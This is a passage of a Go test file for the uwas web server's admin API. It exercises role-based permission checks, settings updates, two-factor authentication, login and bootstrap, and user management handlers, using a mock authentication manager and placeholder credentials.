package admin

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/uwaserver/uwas/internal/auth"
	"github.com/uwaserver/uwas/internal/bandwidth"
	"github.com/uwaserver/uwas/internal/config"
	"github.com/uwaserver/uwas/internal/cronjob"
	"github.com/uwaserver/uwas/internal/doctor"
	"github.com/uwaserver/uwas/internal/logger"
	"github.com/uwaserver/uwas/internal/mcp"
	"github.com/uwaserver/uwas/internal/metrics"
	"github.com/uwaserver/uwas/internal/middleware"
	"github.com/uwaserver/uwas/internal/router"
	"github.com/uwaserver/uwas/internal/webhook"
)

// =============================================================================
// Helper: server with domain that has a real root directory
// =============================================================================

func testServerWithRoot(t *testing.T) (*Server, string) {
	t.Helper()
	dir := t.TempDir()
	root := filepath.Join(dir, "example.com", "public_html")
	os.MkdirAll(root, 0755)

	cfg := &config.Config{
		Global: config.GlobalConfig{
			Admin:   config.AdminConfig{Listen: "127.0.0.1:0"},
			WebRoot: dir,
		},
		Domains: []config.Domain{
			{Host: "example.com", Type: "static", Root: root, SSL: config.SSLConfig{Mode: "auto"}},
			{Host: "api.example.com", Type: "proxy", SSL: config.SSLConfig{Mode: "auto"}},
		},
	}
	log := logger.New("error", "text")
	m := metrics.New()
	s := New(cfg, log, m)
	return s, root
}

// =============================================================================
// Mock AuthManager for multi-user auth tests
// =============================================================================

type mockAuthManager struct {
	users    map[string]*auth.User
	sessions map[string]*auth.Session
}

func newMockAuthManager() *mockAuthManager {
	adminUser := &auth.User{
		ID: "admin-id", Username: "admin", Email: "admin@test.com",
		Role: auth.RoleAdmin, Enabled: true, APIKey: "admin-api-key",
		CreatedAt: time.Now(),
	}
	resellerUser := &auth.User{
		ID: "reseller-id", Username: "reseller", Email: "reseller@test.com",
		Role: auth.RoleReseller, Enabled: true, Domains: []string{"reseller.com"},
		CreatedAt: time.Now(),
	}
	return &mockAuthManager{
		users: map[string]*auth.User{
			"admin":    adminUser,
			"reseller": resellerUser,
		},
		sessions: make(map[string]*auth.Session),
	}
}

func (m *mockAuthManager) Authenticate(username, password string) (*auth.Session, error) {
	u, ok := m.users[username]
	// Accept the legacy fixture password and the policy-compliant strong test
	// password (handlers now enforce a >=12 char minimum).
	if !ok || (password != "password" && password != "S3cure-Passw0rd!") {
		return nil, fmt.Errorf("invalid credentials")
	}
	sess := &auth.Session{
		Token: "session-" + username, UserID: u.ID, Username: u.Username,
		Role: u.Role, Domains: u.Domains, ExpiresAt: time.Now().Add(time.Hour),
	}
	m.sessions[sess.Token] = sess
	return sess, nil
}

func (m *mockAuthManager) AuthenticateFrom(username, password, _ string) (*auth.Session, error) {
	return m.Authenticate(username, password)
}

func (m *mockAuthManager) AuthenticateAPIKey(key string) (*auth.User, error) {
	for _, u := range m.users {
		if u.APIKey == key {
			return u, nil
		}
	}
	return nil, fmt.Errorf("invalid API key")
}

func (m *mockAuthManager) ValidateSession(token string) (*auth.Session, error) {
	sess, ok := m.sessions[token]
	if !ok {
		return nil, fmt.Errorf("invalid session")
	}
	return sess, nil
}

func (m *mockAuthManager) Logout(token string) {
	delete(m.sessions, token)
}

func (m *mockAuthManager) HasPermission(role auth.Role, perm auth.Permission) bool {
	// Mirror auth.rolePermissions so RBAC enforcement is exercised faithfully:
	// admin = all; reseller = domain CRUD + reads + cert; user = read-only.
	switch role {
	case auth.RoleAdmin:
		return true
	case auth.RoleReseller:
		switch perm {
		case auth.PermDomainRead, auth.PermDomainCreate, auth.PermDomainUpdate,
			auth.PermDomainDelete, auth.PermUserRead, auth.PermSystemRead, auth.PermCertManage:
			return true
		}
		return false
	case auth.RoleUser:
		return perm == auth.PermDomainRead || perm == auth.PermSystemRead
	}
	return false
}

func (m *mockAuthManager) CanManageDomain(user *auth.User, domain string) bool {
	if user.Role == auth.RoleAdmin {
		return true
	}
	for _, d := range user.Domains {
		if d == domain {
			return true
		}
	}
	return false
}

func (m *mockAuthManager) GetUser(username string) (*auth.User, bool) {
	u, ok := m.users[username]
	return u, ok
}

func (m *mockAuthManager) GetUserByID(id string) (*auth.User, bool) {
	for _, u := range m.users {
		if u.ID == id {
			return u, true
		}
	}
	return nil, false
}

func (m *mockAuthManager) ListUsers() []*auth.User {
	result := make([]*auth.User, 0, len(m.users))
	for _, u := range m.users {
		result = append(result, u)
	}
	return result
}

func (m *mockAuthManager) CreateUser(username, email, password string, role auth.Role, domains []string) (*auth.User, error) {
	if _, exists := m.users[username]; exists {
		return nil, fmt.Errorf("user already exists")
	}
	u := &auth.User{
		ID: "id-" + username, Username: username, Email: email,
		Role: role, Domains: domains, Enabled: true, CreatedAt: time.Now(),
	}
	m.users[username] = u
	return u, nil
}

func (m *mockAuthManager) CreateFirstAdmin(username, email, password string) (*auth.User, error) {
	if len(m.users) != 0 {
		return nil, fmt.Errorf("bootstrap is already complete")
	}
	return m.CreateUser(username, email, password, auth.RoleAdmin, nil)
}

func (m *mockAuthManager) UpdateUser(username string, updates *auth.User) error {
	u, ok := m.users[username]
	if !ok {
		return fmt.Errorf("user not found")
	}
	if updates.Email != "" {
		u.Email = updates.Email
	}
	if updates.Password != "" {
		u.Password = updates.Password
	}
	if updates.Domains != nil {
		u.Domains = updates.Domains
	}
	return nil
}

func (m *mockAuthManager) DeleteUser(username string) error {
	if _, ok := m.users[username]; !ok {
		return fmt.Errorf("user not found")
	}
	delete(m.users, username)
	return nil
}

func (m *mockAuthManager) RegenerateAPIKey(username string) (string, error) {
	u, ok := m.users[username]
	if !ok {
		return "", fmt.Errorf("user not found")
	}
	u.APIKey = "new-key-" + username
	return u.APIKey, nil
}

func (m *mockAuthManager) ChangePassword(username, currentPassword, newPassword string) error {
	if currentPassword != "password" {
		return fmt.Errorf("invalid current password")
	}
	return nil
}

// helper to add auth context to request
func withAdminContext(r *http.Request) *http.Request {
	user := &auth.User{
		ID: "admin-id", Username: "admin", Role: auth.RoleAdmin, Enabled: true,
	}
	return r.WithContext(auth.WithUser(r.Context(), user))
}

func withResellerContext(r *http.Request) *http.Request {
	user := &auth.User{
		ID: "reseller-id", Username: "reseller", Role: auth.RoleReseller,
		Enabled: true, Domains: []string{"reseller.com"},
	}
	return r.WithContext(auth.WithUser(r.Context(), user))
}

func withUserContext(r *http.Request) *http.Request {
	user := &auth.User{
		ID: "user-id", Username: "user", Role: auth.RoleUser,
		Enabled: true, Domains: []string{"user.com"},
	}
	return r.WithContext(auth.WithUser(r.Context(), user))
}

// TestRequirePermissionRBAC is the regression for VULN-021: the read-only
// `user` role is denied domain writes while reseller/admin are allowed,
// honoring the declared auth.rolePermissions model.
func TestRequirePermissionRBAC(t *testing.T) {
	s := testServer()
	s.authMgr = newMockAuthManager()

	writes := []auth.Permission{auth.PermDomainCreate, auth.PermDomainUpdate, auth.PermDomainDelete}

	for _, perm := range writes {
		// user (read-only) is denied every write permission
		rec := httptest.NewRecorder()
		if s.requirePermission(rec, withUserContext(httptest.NewRequest("POST", "/", nil)), perm) {
			t.Errorf("user role should be denied %s", perm)
		}
		// reseller is allowed domain writes
		rec2 := httptest.NewRecorder()
		if !s.requirePermission(rec2, withResellerContext(httptest.NewRequest("POST", "/", nil)), perm) {
			t.Errorf("reseller role should be allowed %s (status=%d)", perm, rec2.Code)
		}
		// admin is allowed
		rec3 := httptest.NewRecorder()
		if !s.requirePermission(rec3, withAdminContext(httptest.NewRequest("POST", "/", nil)), perm) {
			t.Errorf("admin role should be allowed %s", perm)
		}
	}

	// user CAN still read.
	rec := httptest.NewRecorder()
	if !s.requirePermission(rec, withUserContext(httptest.NewRequest("GET", "/", nil)), auth.PermDomainRead) {
		t.Error("user role should be allowed domain:read")
	}
}

// TestStateChangingRoutesRequireAdmin locks in the RBAC fix: these
// state-changing handlers must reject a non-admin (authenticated) user with
// 403 before performing any action. Regression guard for the missing
// requireAdmin checks.
func TestStateChangingRoutesRequireAdmin(t *testing.T) {
	s := testServer()
	s.SetWebhookManager(webhook.NewManager("", logger.New("error", "text")))
	cases := []struct {
		name    string
		handler func(http.ResponseWriter, *http.Request)
		method  string
		body    string
	}{
		{"doctor_fix", s.handleDoctorFix, "POST", ""},
		{"webhook_create", s.handleWebhookCreate, "POST", `{"url":"https://example.com/h","events":["domain.add"]}`},
		{"webhook_test", s.handleWebhookTest, "POST", `{"url":"https://example.com/h"}`},
		{"webhook_delete", s.handleWebhookDelete, "DELETE", ""},
		{"cloudflare_disconnect", s.handleCloudflareDisconnect, "POST", ""},
		{"cloudflare_cache_purge", s.handleCloudflareCachePurge, "POST", `{"everything":true}`},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			rec := httptest.NewRecorder()
			req := withResellerContext(httptest.NewRequest(tc.method, "/x", strings.NewReader(tc.body)))
			tc.handler(rec, req)
			if rec.Code != http.StatusForbidden {
				t.Errorf("%s: status = %d, want 403 for non-admin", tc.name, rec.Code)
			}
		})
	}
}

// =============================================================================
// Settings tests
// =============================================================================

func TestSettingsGet(t *testing.T) {
	s := testServer()
	s.config.Global.LogLevel = "debug"
	s.config.Global.WebRoot = "/var/www"

	rec := httptest.NewRecorder()
	s.handleSettingsGet(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/settings", nil)))

	if rec.Code != 200 {
		t.Fatalf("status = %d, want 200", rec.Code)
	}
	var body map[string]any
	json.Unmarshal(rec.Body.Bytes(), &body)
	if body["global.log_level"] != "debug" {
		t.Errorf("log_level = %v", body["global.log_level"])
	}
	if body["global.web_root"] != "/var/www" {
		t.Errorf("web_root = %v", body["global.web_root"])
	}
}

func TestSettingsPut(t *testing.T) {
	s := testServer()
	dir := t.TempDir()
	cfgPath := filepath.Join(dir, "uwas.yaml")
	os.WriteFile(cfgPath, []byte("global: {}"), 0644)
	s.SetConfigPath(cfgPath)

	body := strings.NewReader(`{"global.log_level":"warn","global.max_connections":2048}`)
	req := httptest.NewRequest("PUT", "/api/v1/settings", body)
	req.RemoteAddr = "10.0.0.1:1234"
	rec := httptest.NewRecorder()
	s.handleSettingsPut(rec, withAdminContext(req))

	if rec.Code != 200 {
		t.Fatalf("status = %d, want 200", rec.Code)
	}
	if s.config.Global.LogLevel != "warn" {
		t.Errorf("log_level = %q, want warn", s.config.Global.LogLevel)
	}
	if s.config.Global.MaxConnections != 2048 {
		t.Errorf("max_connections = %d, want 2048", s.config.Global.MaxConnections)
	}
}

// Issue #43: saving settings must not overwrite the real API key with the
// masked value returned by SettingsGet (****last4).
func TestSettingsPutSkipsMaskedAPIKey(t *testing.T) {
	s := testServer()
	dir := t.TempDir()
	cfgPath := filepath.Join(dir, "uwas.yaml")
	os.WriteFile(cfgPath, []byte("global: {}"), 0644)
	s.SetConfigPath(cfgPath)
	s.config.Global.Admin.APIKey = "real-secret-api-key-xyz"

	body := strings.NewReader(`{"global.acme.email":"ops@example.com","global.admin.api_key":"****-xyz"}`)
	req := httptest.NewRequest("PUT", "/api/v1/settings", body)
	rec := httptest.NewRecorder()
	s.handleSettingsPut(rec, withAdminContext(req))

	if rec.Code != 200 {
		t.Fatalf("status = %d, want 200, body: %s", rec.Code, rec.Body.String())
	}
	if s.config.Global.Admin.APIKey != "real-secret-api-key-xyz" {
		t.Fatalf("api_key overwritten to %q", s.config.Global.Admin.APIKey)
	}
	if s.config.Global.ACME.Email != "ops@example.com" {
		t.Fatalf("acme.email = %q, want ops@example.com", s.config.Global.ACME.Email)
	}
}

func TestSettingsPutEnablesAuthManager(t *testing.T) {
	s := testServer()
	dir := t.TempDir()
	cfgPath := filepath.Join(dir, "uwas.yaml")
	os.WriteFile(cfgPath, []byte("global: {}"), 0644)
	s.SetConfigPath(cfgPath)
	s.config.Global.WebRoot = dir
	s.authMgr = nil

	req := httptest.NewRequest("PUT", "/api/v1/settings", strings.NewReader(`{"global.users.enabled":true}`))
	rec := httptest.NewRecorder()
	s.handleSettingsPut(rec, withAdminContext(req))

	if rec.Code != 200 {
		t.Fatalf("status = %d, want 200, body: %s", rec.Code, rec.Body.String())
	}
	if s.authMgr == nil {
		t.Fatal("auth manager was not initialized")
	}
	if mgr, ok := s.authMgr.(*auth.Manager); ok {
		mgr.Stop()
	}
}

func TestSettingsPutBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleSettingsPut(rec, withAdminContext(httptest.NewRequest("PUT", "/api/v1/settings", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

// =============================================================================
// 2FA handlers
// =============================================================================

func TestHandle2FAStatus(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handle2FAStatus(rec, httptest.NewRequest("GET", "/api/v1/auth/2fa/status", nil))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
	var body map[string]bool
	json.Unmarshal(rec.Body.Bytes(), &body)
	if body["enabled"] != false {
		t.Error("2FA should not be enabled initially")
	}
}

func TestHandle2FASetupAlreadyEnabled(t *testing.T) {
	s := testServer()
	s.config.Global.Admin.TOTPSecret = "existing-secret"

	rec := httptest.NewRecorder()
	s.handle2FASetup(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/auth/2fa/setup", nil)))
	if rec.Code != 409 {
		t.Errorf("status = %d, want 409", rec.Code)
	}
}

func TestHandle2FASetup(t *testing.T) {
	s := testServer()

	rec := httptest.NewRecorder()
	s.handle2FASetup(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/auth/2fa/setup", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
	var body map[string]string
	json.Unmarshal(rec.Body.Bytes(), &body)
	if body["secret"] == "" {
		t.Error("secret should not be empty")
	}
	if body["uri"] == "" {
		t.Error("uri should not be empty")
	}
	if len(s.pendingTOTP) == 0 {
		t.Error("pendingTOTP should be set")
	}
}

func TestHandle2FAVerifyNoPending(t *testing.T) {
	s := testServer()

	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("POST", "/api/v1/auth/2fa/verify", strings.NewReader(`{"code":"123456"}`)))
	s.handle2FAVerify(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestHandle2FAVerifyBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handle2FAVerify(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/auth/2fa/verify", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestHandle2FAVerifyInvalidCode(t *testing.T) {
	s := testServer()
	s.pendingTOTPMu.Lock()
	if s.pendingTOTP == nil {
		s.pendingTOTP = make(map[string]string)
	}
	s.pendingTOTP["admin"] = "JBSWY3DPEHPK3PXP"
	s.pendingTOTPMu.Unlock()

	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/auth/2fa/verify", strings.NewReader(`{"code":"000000"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handle2FAVerify(rec, withAdminContext(req))
	// code may happen to be valid by chance, but usually 401
	if rec.Code != 200 && rec.Code != 401 {
		t.Errorf("status = %d, want 200 or 401", rec.Code)
	}
}

func TestHandle2FADisableNotEnabled(t *testing.T) {
	s := testServer()

	rec := httptest.NewRecorder()
	s.handle2FADisable(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/auth/2fa/disable", strings.NewReader(`{"code":"123456"}`))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestHandle2FADisableBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handle2FADisable(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/auth/2fa/disable", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestHandle2FADisableInvalidCode(t *testing.T) {
	s := testServer()
	s.config.Global.Admin.TOTPSecret = "JBSWY3DPEHPK3PXP"

	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/auth/2fa/disable", strings.NewReader(`{"code":"000000"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handle2FADisable(rec, withAdminContext(req))
	if rec.Code != 401 && rec.Code != 200 {
		t.Errorf("status = %d, want 401 or 200", rec.Code)
	}
}

// =============================================================================
// Multi-user auth handlers
// =============================================================================

func TestLoginNoAuthMgr(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleLogin(rec, httptest.NewRequest("POST", "/api/v1/auth/login", strings.NewReader(`{"username":"admin","password":"pass"}`)))
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestLoginBadJSON(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	s.handleLogin(rec, httptest.NewRequest("POST", "/api/v1/auth/login", strings.NewReader("not json")))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestLoginMissingFields(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	s.handleLogin(rec, httptest.NewRequest("POST", "/api/v1/auth/login", strings.NewReader(`{"username":"admin"}`)))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestLoginInvalidCredentials(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/auth/login", strings.NewReader(`{"username":"admin","password":"wrong"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleLogin(rec, req)
	if rec.Code != 401 {
		t.Errorf("status = %d, want 401", rec.Code)
	}
}

func TestLoginSuccess(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/auth/login", strings.NewReader(`{"username":"admin","password":"password"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleLogin(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d, want 200, body: %s", rec.Code, rec.Body.String())
	}
	var body map[string]any
	json.Unmarshal(rec.Body.Bytes(), &body)
	if body["status"] != "authenticated" {
		t.Errorf("status = %v", body["status"])
	}
	if body["token"] == nil || body["token"] == "" {
		t.Error("token should be present")
	}
}

func TestAuthBootstrapSuccessThroughMiddleware(t *testing.T) {
	s := testServer()
	s.config.Global.WebRoot = t.TempDir()
	s.config.Global.Users.Enabled = true
	s.config.Global.Admin.APIKey = ""

	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/auth/bootstrap", strings.NewReader(`{"username":"admin","email":"admin@example.com","password":"S3cure-Passw0rd!"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.authMiddleware(s.mux).ServeHTTP(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d, want 200, body: %s", rec.Code, rec.Body.String())
	}
	defer func() {
		if mgr, ok := s.authMgr.(*auth.Manager); ok {
			mgr.Stop()
		}
	}()

	var body map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &body); err != nil {
		t.Fatal(err)
	}
	if body["status"] != "authenticated" {
		t.Errorf("status = %v", body["status"])
	}
	if body["token"] == "" || body["api_key"] == "" {
		t.Fatalf("expected token and api_key, got %#v", body)
	}
	if body["role"] != string(auth.RoleAdmin) {
		t.Errorf("role = %v, want admin", body["role"])
	}
	if _, ok := s.authMgr.GetUser("admin"); !ok {
		t.Fatal("expected admin user to be created")
	}
}

func TestAuthBootstrapForbiddenWithGlobalAPIKey(t *testing.T) {
	s := testServer()
	s.config.Global.WebRoot = t.TempDir()
	s.config.Global.Users.Enabled = true
	s.config.Global.Admin.APIKey = "existing-global-key"

	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/auth/bootstrap", strings.NewReader(`{"username":"admin","password":"secret123"}`))
	s.authMiddleware(s.mux).ServeHTTP(rec, req)
	if rec.Code != 403 {
		t.Fatalf("status = %d, want 403, body: %s", rec.Code, rec.Body.String())
	}
	if mgr, ok := s.authMgr.(*auth.Manager); ok {
		mgr.Stop()
	}
}

func TestAuthBootstrapConflictAfterUserExists(t *testing.T) {
	s := testServer()
	s.config.Global.WebRoot = t.TempDir()
	s.config.Global.Users.Enabled = true
	s.config.Global.Admin.APIKey = ""

	mgr, err := auth.NewManager(s.config.Global.WebRoot, "")
	if err != nil {
		t.Fatal(err)
	}
	defer mgr.Stop()
	if _, err := mgr.CreateUser("admin", "admin@example.com", "secret123", auth.RoleAdmin, nil); err != nil {
		t.Fatal(err)
	}
	s.SetAuthManager(mgr)

	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/auth/bootstrap", strings.NewReader(`{"username":"other","password":"secret123"}`))
	s.authMiddleware(s.mux).ServeHTTP(rec, req)
	if rec.Code != 409 {
		t.Fatalf("status = %d, want 409, body: %s", rec.Code, rec.Body.String())
	}
}

func TestLogoutNoAuthMgr(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleLogout(rec, httptest.NewRequest("POST", "/api/v1/auth/logout", nil))
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestLogoutSuccess(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/auth/logout", strings.NewReader(`{"token":"some-token"}`))
	req.Header.Set("X-Session-Token", "some-token")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleLogout(rec, req)
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
}

func TestAuthMeNoUser(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleAuthMe(rec, httptest.NewRequest("GET", "/api/v1/auth/me", nil))
	if rec.Code != 401 {
		t.Errorf("status = %d, want 401", rec.Code)
	}
}

func TestAuthMeWithUser(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("GET", "/api/v1/auth/me", nil))
	s.handleAuthMe(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d, want 200", rec.Code)
	}
	var body map[string]any
	json.Unmarshal(rec.Body.Bytes(), &body)
	if body["username"] != "admin" {
		t.Errorf("username = %v", body["username"])
	}
}

// =============================================================================
// User management auth handlers
// =============================================================================

func TestUserListAuthNoMgr(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleUserListAuth(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/auth/users", nil)))
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestUserListAuthNoUserCtx(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	s.handleUserListAuth(rec, httptest.NewRequest("GET", "/api/v1/auth/users", nil))
	if rec.Code != 401 {
		t.Errorf("status = %d, want 401", rec.Code)
	}
}

func TestUserListAuthAdmin(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	s.handleUserListAuth(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/auth/users", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d, want 200", rec.Code)
	}
}

func TestUserListAuthReseller(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	s.handleUserListAuth(rec, withResellerContext(httptest.NewRequest("GET", "/api/v1/auth/users", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestUserGetAuthNoMgr(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("GET", "/api/v1/auth/users/admin", nil))
	req.SetPathValue("username", "admin")
	s.handleUserGetAuth(rec, req)
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestUserGetAuthNotFound(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("GET", "/api/v1/auth/users/nobody", nil))
	req.SetPathValue("username", "nobody")
	s.handleUserGetAuth(rec, req)
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestUserGetAuthForbidden(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	req := withResellerContext(httptest.NewRequest("GET", "/api/v1/auth/users/admin", nil))
	req.SetPathValue("username", "admin")
	s.handleUserGetAuth(rec, req)
	if rec.Code != 403 {
		t.Errorf("status = %d, want 403", rec.Code)
	}
}

func TestUserGetAuthSuccess(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("GET", "/api/v1/auth/users/admin", nil))
	req.SetPathValue("username", "admin")
	s.handleUserGetAuth(rec, req)
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
}

func TestUserCreateAuthNoMgr(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleUserCreateAuth(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/auth/users", strings.NewReader(`{}`))))
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestUserCreateAuthNotAdmin(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	s.handleUserCreateAuth(rec, withResellerContext(httptest.NewRequest("POST", "/api/v1/auth/users", strings.NewReader(`{"username":"newuser","email":"a@b.com","password":"pass","role":"user"}`))))
	if rec.Code != 403 {
		t.Errorf("status = %d, want 403", rec.Code)
	}
}

func TestUserCreateAuthInvalidRole(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("POST", "/api/v1/auth/users", strings.NewReader(`{"username":"newuser","email":"a@b.com","password":"pass","role":"superadmin"}`)))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleUserCreateAuth(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestUserCreateAuthSuccess(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	s.config.Global.Users.AllowReseller = true
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("POST", "/api/v1/auth/users", strings.NewReader(`{"username":"newuser","email":"a@b.com","password":"S3cure-Passw0rd!","role":"user","domains":["test.com"]}`)))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleUserCreateAuth(rec, req)
	if rec.Code != 201 {
		t.Errorf("status = %d, want 201, body: %s", rec.Code, rec.Body.String())
	}
}

func TestUserCreateAuthResellerNotAllowed(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	s.config.Global.Users.AllowReseller = false
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("POST", "/api/v1/auth/users", strings.NewReader(`{"username":"newreseller","email":"a@b.com","password":"pass","role":"reseller","domains":["test.com"]}`)))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleUserCreateAuth(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestUserCreateAuthBadJSON(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	s.handleUserCreateAuth(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/auth/users", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestUserUpdateAuthNoMgr(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("PUT", "/api/v1/auth/users/admin", strings.NewReader(`{}`)))
	req.SetPathValue("username", "admin")
	s.handleUserUpdateAuth(rec, req)
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestUserUpdateAuthForbidden(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	email := "new@test.com"
	body := fmt.Sprintf(`{"email":"%s"}`, email)
	rec := httptest.NewRecorder()
	req := withResellerContext(httptest.NewRequest("PUT", "/api/v1/auth/users/admin", strings.NewReader(body)))
	req.SetPathValue("username", "admin")
	s.handleUserUpdateAuth(rec, req)
	if rec.Code != 403 {
		t.Errorf("status = %d, want 403", rec.Code)
	}
}

func TestUserUpdateAuthSuccess(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	email := "new@test.com"
	body := fmt.Sprintf(`{"email":"%s"}`, email)
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("PUT", "/api/v1/auth/users/admin", strings.NewReader(body)))
	req.SetPathValue("username", "admin")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleUserUpdateAuth(rec, req)
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200, body: %s", rec.Code, rec.Body.String())
	}
}

func TestUserUpdateAuthDomainsForbiddenForNonAdmin(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	req := withResellerContext(httptest.NewRequest("PUT", "/api/v1/auth/users/reseller", strings.NewReader(`{"domains":["hack.com"]}`)))
	req.SetPathValue("username", "reseller")
	s.handleUserUpdateAuth(rec, req)
	if rec.Code != 403 {
		t.Errorf("status = %d, want 403", rec.Code)
	}
}

func TestUserDeleteAuthNoMgr(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
